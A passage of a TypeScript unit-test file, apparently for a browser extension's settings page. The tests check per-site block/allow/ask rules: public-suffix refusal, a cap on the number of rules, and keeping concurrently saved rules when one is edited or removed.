      change: (select: HTMLSelectElement) => select.dispatchEvent(new win.Event('change') as unknown as Event),
      alertText,
      saved,
      setConfig: (siteRules: Record<string, SiteRule>) => {
        config = { ...config, safety: { ...config.safety, siteRules } } as PublicConfigSnapshot;
      },
      keyHint: () => (rules.querySelector('[data-testid="site-rule-key"]') as HTMLElement | null)?.textContent ?? ''
    };
  }

  it('9: shows the site a rule applies to, and refuses public suffixes', async () => {
    setLocale('en');
    const ui = settingsSetup({});
    ui.type('https://mail.google.com/inbox');
    expect(ui.keyHint()).toContain('google.com');
    for (const suffix of ['github.io', 'co.uk']) {
      ui.type(suffix);
      ui.add.click();
      await flush();
      expect(ui.alertText(), suffix).toMatch(/one site/i);
    }
    expect(ui.saved).toEqual([]);
  });

  it(`8: refuses a rule past ${MAX_SITE_RULES} with a visible message`, async () => {
    setLocale('en');
    const full = Object.fromEntries(Array.from({ length: MAX_SITE_RULES }, (_, i) => [`site${i}.test`, 'block'])) as Record<
      string,
      SiteRule
    >;
    const ui = settingsSetup(full);
    ui.type('one-more.test');
    ui.add.click();
    await flush();
    expect(ui.alertText()).toContain(String(MAX_SITE_RULES));
    expect(ui.saved).toEqual([]);
  });

  it('11: changing or removing a rule keeps rules saved since the list was drawn', async () => {
    setLocale('en');
    const ui = settingsSetup({ 'a.test': 'block', 'b.test': 'block' });
    ui.setConfig({ 'a.test': 'block', 'b.test': 'block', 'c.test': 'ask' });
    const [first, second] = [...ui.rules.querySelectorAll("[data-testid='site-rule-row']")] as [HTMLElement, HTMLElement];
    const select = first.querySelector('select') as HTMLSelectElement;
    select.value = 'allow';
    ui.change(select);
    await flush();
    expect(ui.saved.at(-1)).toEqual({ 'a.test': 'allow', 'b.test': 'block', 'c.test': 'ask' });
    ui.setConfig({ 'a.test': 'allow', 'b.test': 'block', 'c.test': 'ask', 'd.test': 'ask' });
    (second.querySelector('button') as HTMLButtonElement).click();
    await flush();
    expect(ui.saved.at(-1)).toEqual({ 'a.test': 'allow', 'c.test': 'ask', 'd.test': 'ask' });
  });
});
